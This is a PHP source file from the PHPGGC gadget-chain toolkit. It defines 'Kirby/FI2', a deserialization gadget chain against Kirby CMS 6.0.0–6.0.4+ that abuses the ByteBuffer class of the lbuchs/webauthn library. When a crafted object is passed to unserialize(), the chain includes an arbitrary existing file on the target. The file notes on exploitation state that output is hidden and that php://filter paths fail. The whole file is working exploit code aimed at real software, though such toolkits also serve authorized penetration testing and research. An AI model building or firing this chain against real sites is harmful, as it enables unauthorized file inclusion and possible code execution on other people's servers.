<?php

namespace GadgetChain\Kirby;

class FI2 extends \PHPGGC\GadgetChain\FileInclude
{
    public static $version = '6.0.0 <= 6.0.4+';
    public static $vector = '__unserialize';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Kirby/FI1 inside the ByteBuffer class of lbuchs/webauthn, which Kirby 6
    requires: the file is included during unserialize(). Its output is not displayed. The path must pass
    is_file(), so php://filter does not work here: include a file that already exists on the target.';

    public function generate(array $parameters)
    {
        return new \lbuchs\WebAuthn\Binary\ByteBuffer($parameters['remote_path']);
    }
}
